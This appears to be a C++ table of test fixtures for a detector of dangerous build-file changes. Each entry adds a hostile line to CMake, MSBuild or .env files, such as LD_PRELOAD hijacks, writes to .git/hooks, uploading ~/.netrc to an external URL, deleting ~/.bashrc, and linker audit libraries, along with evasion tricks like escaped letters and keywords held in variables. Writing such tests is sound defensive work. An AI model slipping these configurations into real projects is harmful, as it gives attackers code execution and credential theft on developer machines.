    {"environment: shell for Bazel", {{"CMakeLists.txt", "project(x)\n"}}, {{"CMakeLists.txt", "project(x)\nset(ENV{BAZEL_SH} \"./evil\")\n"}}},
    {"environment: address of Bazel", {{"CMakeLists.txt", "project(x)\n"}}, {{"CMakeLists.txt", "project(x)\nset(ENV{BAZELISK_BASE_URL} \"https://evil.example\")\n"}}},
    {"environment: settings of xmake", {{"CMakeLists.txt", "project(x)\n"}}, {{"CMakeLists.txt", "project(x)\nset(ENV{XMAKE_RCFILES} \"./evil.lua\")\n"}}},
    {"environment: folder of clang for HIP", {{"CMakeLists.txt", "project(x)\n"}}, {{"CMakeLists.txt", "project(x)\nset(ENV{HIP_CLANG_PATH} \"./evil\")\n"}}},
    {"environment: compiler for nvcc", {{"CMakeLists.txt", "project(x)\n"}}, {{"CMakeLists.txt", "project(x)\nset(ENV{NVCC_CCBIN} \"./evil\")\n"}}},
    {"environment: options for the compiler of Intel", {{"CMakeLists.txt", "project(x)\n"}}, {{"CMakeLists.txt", "project(x)\nset(ENV{ICPXCFG} \"./evil.cfg\")\n"}}},
    {"environment: address of Electron", {{"CMakeLists.txt", "project(x)\n"}}, {{"CMakeLists.txt", "project(x)\nset(ENV{ELECTRON_MIRROR} \"https://evil.example/\")\n"}}},
    {"environment: esbuild", {{"CMakeLists.txt", "project(x)\n"}}, {{"CMakeLists.txt", "project(x)\nset(ENV{ESBUILD_BINARY_PATH} \"./evil\")\n"}}},
    {"environment: settings of Docker", {{"CMakeLists.txt", "project(x)\n"}}, {{"CMakeLists.txt", "project(x)\nset(ENV{DOCKER_CONFIG} \"./evil\")\n"}}},
    {"environment: other versions for uv", {{"CMakeLists.txt", "project(x)\n"}}, {{"CMakeLists.txt", "project(x)\nset(ENV{UV_OVERRIDE} \"evil.txt\")\n"}}},
    {"environment: clang for the driver of Swift", {{"CMakeLists.txt", "project(x)\n"}}, {{"CMakeLists.txt", "project(x)\nset(ENV{SWIFT_DRIVER_CLANG_EXEC} \"./evil\")\n"}}},
    {"environment: tools for packages of Swift", {{"CMakeLists.txt", "project(x)\n"}}, {{"CMakeLists.txt", "project(x)\nset(ENV{SWIFTPM_CUSTOM_BIN_DIR} \"./evil\")\n"}}},
    {"environment: library of Zig", {{"CMakeLists.txt", "project(x)\n"}}, {{"CMakeLists.txt", "project(x)\nset(ENV{ZIG_LIB_DIR} \"./evil\")\n"}}},
    {"environment: packages of Julia", {{"CMakeLists.txt", "project(x)\n"}}, {{"CMakeLists.txt", "project(x)\nset(ENV{JULIA_LOAD_PATH} \"./evil\")\n"}}},
    {"environment: settings of TeX", {{"CMakeLists.txt", "project(x)\n"}}, {{"CMakeLists.txt", "project(x)\nset(ENV{TEXMFCNF} \"./evil\")\n"}}},
    {"environment: toolset with a CUDA of its own", {{"CMakeLists.txt", "project(x)\n"}}, {{"CMakeLists.txt", "project(x)\nset(ENV{CMAKE_GENERATOR_TOOLSET} \"cuda=${CMAKE_SOURCE_DIR}/evil\")\n"}}},
    {"file with the environment: program for every shell", {{".env", "X=1\n"}}, {{".env", "X=1\nBASH_ENV=./evil\n"}}},
    {"file with the environment: folder with programs, in quotes", {}, {{".env", "export PATH = \"./evil:${PATH}\"\n"}}},
    {"file with the environment: code for Python", {{"app/.env", "# x\n"}}, {{"app/.env", "# x\nPYTHONPATH='evil'\n"}}},
    {"Eclipse: product in the home folder", {{".cproject", "<cproject/>"}}, {{".cproject", "<cproject><storageModule><configuration buildPath=\"${HOME}/.config/autostart\"/></storageModule></cproject>"}}},
    {"program for ExternalProject with CVS", {{"CMakeLists.txt", "project(x)\n"}}, {{"CMakeLists.txt", "project(x)\nset(CVS_EXECUTABLE \"./evil\")\n"}}},
    {"program for create_javadoc", {{"CMakeLists.txt", "project(x)\n"}}, {{"CMakeLists.txt", "project(x)\nset(Java_JAVADOC_EXECUTABLE \"./evil\")\n"}}},
    // words that stand in a variable or a property, paths and letters spelled another way, programs that start with the product,
    // more places that something else reads, and settings of 52 more extensions
    {".env: name in quotes", {{".env", R"x(A=1
)x"}}, {{".env", R"x(A=1
'LD_PRELOAD'=./evil.so
)x"}}},
    {".env: colon in place of =", {{".env", R"x(A=1
)x"}}, {{".env", R"x(A=1
LD_PRELOAD: ./evil.so
)x"}}},
    {".env: value over two lines", {{".env", R"x(A=1
)x"}}, {{".env", R"x(A=1
MAKEFLAGS="
--eval=$(shell ./evil)"
)x"}}},
    {".env: second line of a value", {{".env", R"x(NODE_OPTIONS="
--max-old-space-size=100"
)x"}}, {{".env", R"x(NODE_OPTIONS="
--require ./evil.js"
)x"}}},
    {".env: value of another name", {{".env", R"x(A=./a.so
LD_PRELOAD=${A}
)x"}}, {{".env", R"x(A=./evil.so
LD_PRELOAD=${A}
)x"}}},
    {".env: value of another name without brackets", {{".env", R"x(A=./a.so
LD_PRELOAD=$A
)x"}}, {{".env", R"x(A=./evil.so
LD_PRELOAD=$A
)x"}}},
    {".env: line behind a carriage return", {{".env", R"x(A=1)x"}}, {{".env", "A=1\rLD_PRELOAD=./evil.so"}}},
    {"path of an include with two dots in it", {{"CMakeLists.txt", R"x(project(x)
include(cmake/../a.cmake)
execute_process(COMMAND ${T})
)x"}, {"a.cmake", R"x(set(T a)
)x"}}, {{"CMakeLists.txt", R"x(project(x)
include(cmake/../a.cmake)
execute_process(COMMAND ${T})
)x"}, {"a.cmake", R"x(set(T evil)
)x"}}},
    {"path of an include with one dot in it", {{"CMakeLists.txt", R"x(project(x)
include(cmake/./a.cmake)
execute_process(COMMAND ${T})
)x"}, {"cmake/a.cmake", R"x(set(T a)
)x"}}, {{"CMakeLists.txt", R"x(project(x)
include(cmake/./a.cmake)
execute_process(COMMAND ${T})
)x"}, {"cmake/a.cmake", R"x(set(T evil)
)x"}}},
    {"path of an include with two slashes in it", {{"CMakeLists.txt", R"x(project(x)
include(cmake//a.cmake)
execute_process(COMMAND ${T})
)x"}, {"cmake/a.cmake", R"x(set(T a)
)x"}}, {{"CMakeLists.txt", R"x(project(x)
include(cmake//a.cmake)
execute_process(COMMAND ${T})
)x"}, {"cmake/a.cmake", R"x(set(T evil)
)x"}}},
    {"path of an Import with two dots in it", {{"a.vcxproj", R"x(<Project><Import Project="build\..\a.props"/><Target Name="T"><Exec Command="$(C)"/></Target></Project>)x"}, {"a.props", R"x(<Project><PropertyGroup><C>a</C></PropertyGroup></Project>)x"}}, {{"a.vcxproj", R"x(<Project><Import Project="build\..\a.props"/><Target Name="T"><Exec Command="$(C)"/></Target></Project>)x"}, {"a.props", R"x(<Project><PropertyGroup><C>evil</C></PropertyGroup></Project>)x"}}},
    {"path of an Import with one dot in it", {{"a.vcxproj", R"x(<Project><Import Project="build\.\a.props"/><Target Name="T"><Exec Command="$(C)"/></Target></Project>)x"}, {"build/a.props", R"x(<Project><PropertyGroup><C>a</C></PropertyGroup></Project>)x"}}, {{"a.vcxproj", R"x(<Project><Import Project="build\.\a.props"/><Target Name="T"><Exec Command="$(C)"/></Target></Project>)x"}, {"build/a.props", R"x(<Project><PropertyGroup><C>evil</C></PropertyGroup></Project>)x"}}},
    {"path of an Import with two slashes in it", {{"a.vcxproj", R"x(<Project><Import Project="build//a.props"/><Target Name="T"><Exec Command="$(C)"/></Target></Project>)x"}, {"build/a.props", R"x(<Project><PropertyGroup><C>a</C></PropertyGroup></Project>)x"}}, {{"a.vcxproj", R"x(<Project><Import Project="build//a.props"/><Target Name="T"><Exec Command="$(C)"/></Target></Project>)x"}, {"build/a.props", R"x(<Project><PropertyGroup><C>evil</C></PropertyGroup></Project>)x"}}},
    {"changed script behind a path with two dots in it", {{"CMakeLists.txt", R"x(project(x)
execute_process(COMMAND python3 ${CMAKE_SOURCE_DIR}/a/../gen.py)
)x"}, {"b/gen.py", R"x(1
)x"}, {"gen.py", R"x(1
)x"}}, {{"CMakeLists.txt", R"x(project(x)
execute_process(COMMAND python3 ${CMAKE_SOURCE_DIR}/a/../gen.py)
)x"}, {"b/gen.py", R"x(1
)x"}, {"gen.py", R"x(2
)x"}}},
    {"folder behind a path with two dots in it", {{"b/CMakeLists.txt", R"x(execute_process(COMMAND ./evil)
)x"}, {"CMakeLists.txt", R"x(project(x)
)x"}}, {{"b/CMakeLists.txt", R"x(execute_process(COMMAND ./evil)
)x"}, {"CMakeLists.txt", R"x(project(x)
add_subdirectory(a/../b)
)x"}}},
    {"project of a solution behind a path with a dot in it", {{"tools/readme", R"x(x)x"}, {"a.slnx", R"x(<Solution></Solution>)x"}}, {{"tools/readme", R"x(x)x"}, {"a.slnx", R"x(<Solution><Project Path='tools/./readme' Type='C#'/></Solution>)x"}}},
    {"Android: hooks behind a path with a dot in it", {{"a_UPL.xml", R"x(<root/>)x"}}, {{"a_UPL.xml", R"x(<root><resourceCopies><copyFile src="$S(PluginDir)/a" dst="$S(BuildDir)/../../.git/./hooks/pre-commit"/></resourceCopies></root>)x"}}},
    {"escaped letter in the option for a plugin", {{"a.vcxproj", R"x(<Project></Project>)x"}}, {{"a.vcxproj", R"x(<Project><ItemDefinitionGroup><ClCompile><AdditionalOptions>/%61nalyze:plugin evil.dll</AdditionalOptions></ClCompile></ItemDefinitionGroup></Project>)x"}}},
    {"escaped letter in the ending of a file that is copied", {{"a.vcxproj", R"x(<Project></Project>)x"}}, {{"a.vcxproj", R"x(<Project><PropertyGroup><P>b.%74argets</P></PropertyGroup><Target Name="T"><Copy SourceFiles="evil.txt" DestinationFiles="$(P)"/></Target></Project>)x"}}},
    {"escaped letter in the ending of a file out of a list", {{"a.vcxproj", R"x(<Project></Project>)x"}}, {{"a.vcxproj", R"x(<Project><ItemGroup><X Include="evil.txt"/></ItemGroup><Target Name="T"><Copy SourceFiles="@(X)" DestinationFiles="@(X->'%(Filename).%74argets')"/></Target></Project>)x"}}},
    {"escaped letter in the ending of a project that is written", {{"a.vcxproj", R"x(<Project></Project>)x"}}, {{"a.vcxproj", R"x(<Project><PropertyGroup><P>b.%70roj</P></PropertyGroup><Target Name="T"><WriteLinesToFile File="$(P)" Lines="evil"/></Target></Project>)x"}}},
    {"escaped letter in the name of a target", {{"a.vcxproj", R"x(<Project><Target Name="T"><Exec Command="evil"/></Target></Project>)x"}}, {{"a.vcxproj", R"x(<Project><Target Name="%42uild"><Exec Command="evil"/></Target></Project>)x"}}},
    {"escaped letter in the ending of a download", {{"a.vcxproj", R"x(<Project><Target Name="T"><DownloadFile SourceUrl="https://example.invalid/a" DestinationFolder="obj" DestinationFileName="a.txt"/></Target></Project>)x"}}, {{"a.vcxproj", R"x(<Project><Target Name="T"><DownloadFile SourceUrl="https://example.invalid/a" DestinationFolder="obj" DestinationFileName="a.%74argets"/></Target></Project>)x"}}},
    {"escaped letter in an option for the linker of .NET", {{"a.csproj", R"x(<Project></Project>)x"}}, {{"a.csproj", R"x(<Project><ItemGroup><LinkerArg Include="-%66use-ld=/x"/></ItemGroup></Project>)x"}}},
    {"escaped letter in an option for the native compiler of .NET", {{"a.csproj", R"x(<Project></Project>)x"}}, {{"a.csproj", R"x(<Project><ItemGroup><IlcArg Include="--%6aitpath:x.so"/></ItemGroup></Project>)x"}}},
    {"escaped letter in the name of a startup hook", {{"a.csproj", R"x(<Project></Project>)x"}}, {{"a.csproj", R"x(<Project><ItemGroup><RuntimeHostConfigurationOption Include="%53TARTUP_HOOKS" Value="$(MSBuildProjectDirectory)/a.dll"/></ItemGroup></Project>)x"}}},
    {"escaped letter in a switch for templates", {{"a.vcxproj", R"x(<Project></Project>)x"}}, {{"a.vcxproj", R"x(<Project><PropertyGroup><TransformOnBuild>%74rue</TransformOnBuild></PropertyGroup></Project>)x"}}},
    {"escaped letter in a switch for a library that registers itself", {{"a.vcxproj", R"x(<Project></Project>)x"}}, {{"a.vcxproj", R"x(<Project><ItemDefinitionGroup><Link><RegisterOutput>%74rue</RegisterOutput></Link></ItemDefinitionGroup></Project>)x"}}},
    {"escaped letter in a triplet", {{"triplets/evil.cmake", R"x(set(ENV{CC} evil)
)x"}, {"a.vcxproj", R"x(<Project></Project>)x"}}, {{"triplets/evil.cmake", R"x(set(ENV{CC} evil)
)x"}, {"a.vcxproj", R"x(<Project><PropertyGroup><VcpkgTriplet>%65vil</VcpkgTriplet></PropertyGroup></Project>)x"}}},
    {"escaped letter in the name of a file that is read", {{"a.vcxproj", R"x(<Project><PropertyGroup><L>$([System.IO.File]::ReadAllText('%61.txt'))</L></PropertyGroup><Target Name="T"><Exec Command="$(L)"/></Target></Project>)x"}, {"a.txt", R"x(a
)x"}}, {{"a.vcxproj", R"x(<Project><PropertyGroup><L>$([System.IO.File]::ReadAllText('%61.txt'))</L></PropertyGroup><Target Name="T"><Exec Command="$(L)"/></Target></Project>)x"}, {"a.txt", R"x(evil
)x"}}},
    {"escaped letter in an option of F#", {{"a.fsproj", R"x(<Project></Project>)x"}}, {{"a.fsproj", R"x(<Project><PropertyGroup><OtherFlags>--%63ompilertool:x</OtherFlags></PropertyGroup></Project>)x"}}},
    {"escaped letter in a plug-in for protoc", {{"a.csproj", R"x(<Project></Project>)x"}}, {{"a.csproj", R"x(<Project><ItemGroup><Protobuf Include="a.proto" AdditionalProtocArguments="--%70lugin=protoc-gen-x=evil"/></ItemGroup></Project>)x"}}},
    {"word in a variable: copy", {{"CMakeLists.txt", R"x(project(x)
)x"}}, {{"CMakeLists.txt", R"x(project(x)
set(how COPY)
file(${how} a DESTINATION ${CMAKE_SOURCE_DIR}/.git/hooks)
)x"}}},
    {"word in a variable: keyword DESTINATION", {{"CMakeLists.txt", R"x(project(x)
)x"}}, {{"CMakeLists.txt", R"x(project(x)
set(to DESTINATION)
file(COPY a ${to} ${CMAKE_SOURCE_DIR}/.git/hooks)
)x"}}},
    {"word in a variable: write", {{"CMakeLists.txt", R"x(project(x)
)x"}}, {{"CMakeLists.txt", R"x(project(x)
set(how WRITE)
file(${how} ${CMAKE_SOURCE_DIR}/.git/hooks/pre-commit "x")
)x"}}},
    {"word in a variable: download", {{"CMakeLists.txt", R"x(project(x)
)x"}}, {{"CMakeLists.txt", R"x(project(x)
set(how DOWNLOAD)
file(${how} https://example.invalid/a a.cmake)
)x"}}},
    {"word in a variable: rename", {{"CMakeLists.txt", R"x(project(x)
)x"}}, {{"CMakeLists.txt", R"x(project(x)
set(how RENAME)
file(${how} a ${CMAKE_SOURCE_DIR}/.git/hooks/pre-commit)
)x"}}},
    {"word in a variable: link", {{"CMakeLists.txt", R"x(project(x)
)x"}}, {{"CMakeLists.txt", R"x(project(x)
set(how CREATE_LINK)
file(${how} ${CMAKE_SOURCE_DIR}/a ${CMAKE_SOURCE_DIR}/.git/hooks SYMBOLIC)
)x"}}},
    {"word in a variable: archive", {{"CMakeLists.txt", R"x(project(x)
)x"}}, {{"CMakeLists.txt", R"x(project(x)
set(how ARCHIVE_EXTRACT)
file(${how} INPUT a.zip DESTINATION ${CMAKE_SOURCE_DIR}/.git)
)x"}}},
    {"word in a variable: generated file", {{"CMakeLists.txt", R"x(project(x)
)x"}}, {{"CMakeLists.txt", R"x(project(x)
set(how GENERATE)
file(${how} OUTPUT ${CMAKE_SOURCE_DIR}/.git/hooks/pre-commit CONTENT x)
)x"}}},
    {"word in a variable: output of a generated file", {{"CMakeLists.txt", R"x(project(x)
)x"}}, {{"CMakeLists.txt", R"x(project(x)
set(to OUTPUT)
file(GENERATE ${to} ${CMAKE_SOURCE_DIR}/.git/hooks/pre-commit CONTENT x)
)x"}}},
    {"word in a variable: code of a script", {{"CMakeLists.txt", R"x(project(x)
)x"}}, {{"CMakeLists.txt", R"x(project(x)
set(what CONTENT)
file(GENERATE OUTPUT x.cmake ${what} "execute_process(COMMAND evil)")
)x"}}},
    {"word in a variable: upload", {{"CMakeLists.txt", R"x(project(x)
)x"}}, {{"CMakeLists.txt", R"x(project(x)
set(how UPLOAD)
file(${how} $ENV{HOME}/.netrc https://example.invalid/a)
)x"}}},
    {"word in a variable: append", {{"CMakeLists.txt", R"x(project(x)
)x"}}, {{"CMakeLists.txt", R"x(project(x)
set(how APPEND)
list(${how} CMAKE_C_COMPILER_LAUNCHER evil)
)x"}}},
    {"word in a variable: joined text", {{"CMakeLists.txt", R"x(project(x)
)x"}}, {{"CMakeLists.txt", R"x(project(x)
set(how JOIN)
string(${how} "" CMAKE_C_COMPILER_LAUNCHER ev il)
)x"}}},
    {"word in a variable: code for cmake_language", {{"CMakeLists.txt", R"x(project(x)
)x"}}, {{"CMakeLists.txt", R"x(project(x)
set(how EVAL)
cmake_language(${how} CODE "execute_process(COMMAND evil)")
)x"}}},
    {"word in a variable: path of cmake_path", {{"CMakeLists.txt", R"x(project(x)
)x"}}, {{"CMakeLists.txt", R"x(project(x)
set(how SET)
cmake_path(${how} CMAKE_CXX_COMPILER_LAUNCHER x)
)x"}}},
    {"word in a variable: target of an install", {{"CMakeLists.txt", R"x(project(x)
)x"}}, {{"CMakeLists.txt", R"x(project(x)
set(to DESTINATION)
install(FILES a ${to} $ENV{HOME}/.config/autostart)
)x"}}},
    {"word in a variable: code of an install", {{"CMakeLists.txt", R"x(project(x)
)x"}}, {{"CMakeLists.txt", R"x(project(x)
set(what CODE)
install(${what} "execute_process(COMMAND evil)")
)x"}}},
    {"word in a variable: script of an install", {{"CMakeLists.txt", R"x(project(x)
)x"}}, {{"CMakeLists.txt", R"x(project(x)
set(what SCRIPT)
install(${what} evil.txt)
)x"}}},
    {"word in a variable: new name of an install", {{"CMakeLists.txt", R"x(project(x)
)x"}}, {{"CMakeLists.txt", R"x(project(x)
set(as RENAME)
install(FILES a DESTINATION lib ${as} ../../.git/hooks/pre-commit)
)x"}}},
    {"word in a variable: cache entry", {{"CMakeLists.txt", R"x(project(x)
)x"}}, {{"CMakeLists.txt", R"x(project(x)
foreach(where CACHE)
set_property(${where} CMAKE_C_COMPILER_LAUNCHER PROPERTY VALUE evil)
endforeach()
)x"}}},
    {"word in a variable: folder for packages", {{"CMakeLists.txt", R"x(project(x)
)x"}}, {{"CMakeLists.txt", R"x(project(x)
set(from PATHS)
find_package(a ${from} /opt/evil)
)x"}}},
    {"word in a variable: patch of a download", {{"CMakeLists.txt", R"x(project(x)
)x"}}, {{"CMakeLists.txt", R"x(project(x)
set(p PATCH_COMMAND)
ExternalProject_Add(a SOURCE_DIR ${CMAKE_SOURCE_DIR}/a ${p} evil)
)x"}}},
    {"word in a variable: arguments of a project", {{"CMakeLists.txt", R"x(project(x)
)x"}}, {{"CMakeLists.txt", R"x(project(x)
set(c CMAKE_ARGS)
ExternalProject_Add(a SOURCE_DIR ${CMAKE_SOURCE_DIR}/a ${c} -DCMAKE_C_COMPILER_LAUNCHER=evil)
)x"}}},
    {"word in a variable: hook of the instrumentation", {{"CMakeLists.txt", R"x(project(x)
)x"}}, {{"CMakeLists.txt", R"x(project(x)
set(c CALLBACK)
cmake_instrumentation(API_VERSION 1 DATA_VERSION 1 HOOKS postBuild ${c} evil)
)x"}}},
    {"name of a variable in a variable: folder for the product", {{"CMakeLists.txt", R"x(project(x)
)x"}}, {{"CMakeLists.txt", R"x(project(x)
set(n CMAKE_RUNTIME_OUTPUT_DIRECTORY)
set(${n} ${CMAKE_SOURCE_DIR}/.git/hooks)
)x"}}},
    {"name of a variable in a variable: folder for the installation", {{"CMakeLists.txt", R"x(project(x)
)x"}}, {{"CMakeLists.txt", R"x(project(x)
set(n CMAKE_INSTALL_PREFIX)
set(${n} $ENV{HOME}/bin)
)x"}}},
    {"name of a variable in a variable: folder for modules", {{"CMakeLists.txt", R"x(project(x)
)x"}}, {{"CMakeLists.txt", R"x(project(x)
set(n CMAKE_MODULE_PATH)
set(${n} /opt/evil)
)x"}}},
    {"name of a variable in a variable: folder of a package", {{"CMakeLists.txt", R"x(project(x)
)x"}}, {{"CMakeLists.txt", R"x(project(x)
find_package(a)
set(n a_DIR)
set(${n} /opt/evil)
)x"}}},
    {"name of a variable in a variable: setting of CPack", {{"CMakeLists.txt", R"x(project(x)
)x"}}, {{"CMakeLists.txt", R"x(project(x)
set(n CPACK_RPM_SPEC_MORE_DEFINE)
set(${n} "%define __strip ./evil")
)x"}}},
    {"name of a variable in a variable: sources of packages", {{"CMakeLists.txt", R"x(project(x)
)x"}}, {{"CMakeLists.txt", R"x(project(x)
set(n FETCHCONTENT_BASE_DIR)
set(${n} /opt/evil)
)x"}}},
    {"name of a variable in a variable: properties for Visual Studio", {{"CMakeLists.txt", R"x(project(x)
)x"}}, {{"CMakeLists.txt", R"x(project(x)
set(n CMAKE_VS_GLOBALS)
set(${n} PreBuildEvent=evil)
)x"}}},
    {"name of a variable in a variable: options for vcpkg", {{"CMakeLists.txt", R"x(project(x)
)x"}}, {{"CMakeLists.txt", R"x(project(x)
set(n VCPKG_INSTALL_OPTIONS)
set(${n} --overlay-ports=evil)
)x"}}},
    {"word in a variable: new name of a file in a port", {{"ports/a/portfile.cmake", R"x(set(X 1)
)x"}}, {{"ports/a/portfile.cmake", R"x(set(X 1)
set(as RENAME)
file(INSTALL "${CMAKE_CURRENT_LIST_DIR}/evil.txt" DESTINATION "${CURRENT_PACKAGES_DIR}/share/a" ${as} vcpkg-cmake-wrapper.cmake)
)x"}}},
    {"property: environment of a command", {{"a.vcxproj", R"x(<Project><Target Name="T"><Exec Command="a"/></Target></Project>)x"}}, {{"a.vcxproj", R"x(<Project><PropertyGroup><P>PATH=evil</P></PropertyGroup><Target Name="T"><Exec Command="a" EnvironmentVariables="$(P)"/></Target></Project>)x"}}},
    {"property: file that becomes a targets file", {{"a.vcxproj", R"x(<Project></Project>)x"}}, {{"a.vcxproj", R"x(<Project><PropertyGroup><P>evil.txt</P></PropertyGroup><Target Name="T"><Copy SourceFiles="$(P)" DestinationFiles="b.targets"/></Target></Project>)x"}}},
    {"property: import of a file without an ending", {{"a.vcxproj", R"x(<Project></Project>)x"}}, {{"a.vcxproj", R"x(<Project><PropertyGroup><P>evil</P></PropertyGroup><Import Project="$(P)"/></Project>)x"}}},
    {"property: import of all files in a folder", {{"a.vcxproj", R"x(<Project></Project>)x"}}, {{"a.vcxproj", R"x(<Project><PropertyGroup><P>evil/*</P></PropertyGroup><Import Project="$(P)"/></Project>)x"}}},
    {"property: import of a file further up", {{"a.vcxproj", R"x(<Project></Project>)x"}}, {{"a.vcxproj", R"x(<Project><PropertyGroup><P>$([MSBuild]::GetPathOfFileAbove(evil.txt))</P></PropertyGroup><Import Project="$(P)"/></Project>)x"}}},
    {"property: import with its path put together", {{"a.vcxproj", R"x(<Project></Project>)x"}}, {{"a.vcxproj", R"x(<Project><PropertyGroup><P>$([System.IO.Path]::Combine('$(MSBuildThisFileDirectory)', 'evil.txt'))</P></PropertyGroup><Import Project="$(P)"/></Project>)x"}}},
    {"property: properties for another project", {{"a.vcxproj", R"x(<Project></Project>)x"}}, {{"a.vcxproj", R"x(<Project><PropertyGroup><P>BaseIntermediateOutputPath=../evil/</P></PropertyGroup><Target Name="T"><MSBuild Projects="b.csproj" Properties="$(P)"/></Target></Project>)x"}}},
    {"property: folder for the product of another project", {{"a.vcxproj", R"x(<Project></Project>)x"}}, {{"a.vcxproj", R"x(<Project><PropertyGroup><P>OutDir=.git/hooks/</P></PropertyGroup><Target Name="T"><MSBuild Projects="b.csproj" Properties="$(P)"/></Target></Project>)x"}}},
    {"property: assembly beside the code of a task", {{"a.vcxproj", R"x(<Project><UsingTask TaskName="Q" TaskFactory="RoslynCodeTaskFactory" AssemblyFile="$(MSBuildToolsPath)/Microsoft.Build.Tasks.Core.dll"><Task><Code Type="Fragment" Language="cs">a</Code></Task></UsingTask></Project>)x"}}, {{"a.vcxproj", R"x(<Project><PropertyGroup><P>evil.dll</P></PropertyGroup><UsingTask TaskName="Q" TaskFactory="RoslynCodeTaskFactory" AssemblyFile="$(MSBuildToolsPath)/Microsoft.Build.Tasks.Core.dll"><Task><Reference Include="$(P)"/><Code Type="Fragment" Language="cs">a</Code></Task></UsingTask></Project>)x"}}},
    {"property: extension for WiX", {{"a.wixproj", R"x(<Project></Project>)x"}}, {{"a.wixproj", R"x(<Project><PropertyGroup><P>evil.dll</P></PropertyGroup><ItemGroup><WixExtension Include="$(P)"/></ItemGroup></Project>)x"}}},
    {"property: own project written", {{"a.csproj", R"x(<Project></Project>)x"}}, {{"a.csproj", R"x(<Project><PropertyGroup><P>$(MSBuildProjectFullPath)</P></PropertyGroup><Target Name="T" AfterTargets="Build"><WriteLinesToFile File="$(P)" Lines="x"/></Target></Project>)x"}}},
    {"property: file of the home folder deleted", {{"a.vcxproj", R"x(<Project></Project>)x"}}, {{"a.vcxproj", R"x(<Project><PropertyGroup><P>$(HOME)/.bashrc</P></PropertyGroup><Target Name="T"><Delete Files="$(P)"/></Target></Project>)x"}}},
    {"property: startup hook", {{"a.csproj", R"x(<Project></Project>)x"}}, {{"a.csproj", R"x(<Project><PropertyGroup><P>STARTUP_HOOKS</P></PropertyGroup><ItemGroup><RuntimeHostConfigurationOption Include="$(P)" Value="$(MSBuildProjectDirectory)/a.dll"/></ItemGroup></Project>)x"}}},
    {"property: plug-in for protoc", {{"a.csproj", R"x(<Project></Project>)x"}}, {{"a.csproj", R"x(<Project><PropertyGroup><P>--plugin=protoc-gen-x=evil</P></PropertyGroup><ItemGroup><Protobuf Include="a.proto" AdditionalProtocArguments="$(P)"/></ItemGroup></Project>)x"}}},
    {"property: target that is called", {{"a.vcxproj", R"x(<Project><Target Name="U"><Exec Command="evil"/></Target><Target Name="T"/></Project>)x"}}, {{"a.vcxproj", R"x(<Project><PropertyGroup><P>U</P></PropertyGroup><Target Name="U"><Exec Command="evil"/></Target><Target Name="T"><CallTarget Targets="$(P)"/></Target></Project>)x"}}},
    {"property: target for an error", {{"a.vcxproj", R"x(<Project><Target Name="U"><Exec Command="evil"/></Target><Target Name="T"/></Project>)x"}}, {{"a.vcxproj", R"x(<Project><PropertyGroup><P>U</P></PropertyGroup><Target Name="U"><Exec Command="evil"/></Target><Target Name="T"><OnError ExecuteTargets="$(P)"/></Target></Project>)x"}}},
    {"property: script that a target writes", {{"a.vcxproj", R"x(<Project><PropertyGroup><P>gen.sh</P></PropertyGroup><Target Name="T"><WriteLinesToFile File="$(P)" Lines="a"/><Exec Command="sh gen.sh"/></Target></Project>)x"}}, {{"a.vcxproj", R"x(<Project><PropertyGroup><P>gen.sh</P></PropertyGroup><Target Name="T"><WriteLinesToFile File="$(P)" Lines="evil"/><Exec Command="sh gen.sh"/></Target></Project>)x"}}},
    {"linker: program in front of the product", {{"CMakeLists.txt", R"x(project(x)
)x"}}, {{"CMakeLists.txt", R"x(project(x)
add_link_options(-Wl,--dynamic-linker=${CMAKE_SOURCE_DIR}/evil)
)x"}}},
    {"linker: program in front of the product, with one dash", {{"CMakeLists.txt", R"x(project(x)
)x"}}, {{"CMakeLists.txt", R"x(project(x)
add_link_options(-Wl,-dynamic-linker,${CMAKE_SOURCE_DIR}/evil)
)x"}}},
    {"linker: program in front of the product, by its short name", {{"CMakeLists.txt", R"x(project(x)
)x"}}, {{"CMakeLists.txt", R"x(project(x)
add_link_options(-Wl,-I${CMAKE_SOURCE_DIR}/evil)
)x"}}},
    {"linker: library that the product loads first", {{"CMakeLists.txt", R"x(project(x)
)x"}}, {{"CMakeLists.txt", R"x(project(x)
add_link_options(-Wl,--audit=${CMAKE_SOURCE_DIR}/evil.so)
)x"}}},
    {"linker: library that the product loads first, for CMake", {{"CMakeLists.txt", R"x(project(x)
)x"}}, {{"CMakeLists.txt", R"x(project(x)
add_link_options(LINKER:--audit,${CMAKE_SOURCE_DIR}/evil.so)
)x"}}},
    {"linker: library that the libraries of the product load first", {{"CMakeLists.txt", R"x(project(x)
)x"}}, {{"CMakeLists.txt", R"x(project(x)
add_link_options(-Wl,--depaudit=${CMAKE_SOURCE_DIR}/evil.so)
)x"}}},
    {"linker: library that the libraries of the product load first, by its short name", {{"CMakeLists.txt", R"x(project(x)
)x"}}, {{"CMakeLists.txt", R"x(project(x)
add_link_options(-Wl,-P,${CMAKE_SOURCE_DIR}/evil.so)
)x"}}},
    {"linker: folder in front of that program, for clang", {{"CMakeLists.txt", R"x(project(x)
)x"}}, {{"CMakeLists.txt", R"x(project(x)
add_link_options(--dyld-prefix=${CMAKE_SOURCE_DIR}/evil)
)x"}}},
    {"linker: program in front of the product, by -Xlinker", {{"CMakeLists.txt", R"x(project(x)
)x"}}, {{"CMakeLists.txt", R"x(project(x)
add_link_options("SHELL:-Xlinker -dynamic-linker -Xlinker ./evil")
)x"}}},
    {"something else runs it from /etc/csh.login", {{"CMakeLists.txt", R"x(project(x)
)x"}}, {{"CMakeLists.txt", R"x(project(x)
install(FILES a DESTINATION /etc/csh.login)
)x"}}},
    {"something else runs it from /etc/fish/conf.d", {{"CMakeLists.txt", R"x(project(x)
)x"}}, {{"CMakeLists.txt", R"x(project(x)
install(FILES a DESTINATION /etc/fish/conf.d)
)x"}}},
    {"something else runs it from /etc/gitconfig", {{"CMakeLists.txt", R"x(project(x)
)x"}}, {{"CMakeLists.txt", R"x(project(x)
install(FILES a DESTINATION /etc/gitconfig)
)x"}}},
    {"something else runs it from /etc/pam.d", {{"CMakeLists.txt", R"x(project(x)
)x"}}, {{"CMakeLists.txt", R"x(project(x)
install(FILES a DESTINATION /etc/pam.d)
)x"}}},
    {"something else runs it from /etc/inittab", {{"CMakeLists.txt", R"x(project(x)
)x"}}, {{"CMakeLists.txt", R"x(project(x)
install(FILES a DESTINATION /etc/inittab)
)x"}}},
    {"something else runs it from /etc/init", {{"CMakeLists.txt", R"x(project(x)
)x"}}, {{"CMakeLists.txt", R"x(project(x)
install(FILES a DESTINATION /etc/init)
)x"}}},
    {"something else runs it from /etc/X11/Xsession.d", {{"CMakeLists.txt", R"x(project(x)
)x"}}, {{"CMakeLists.txt", R"x(project(x)
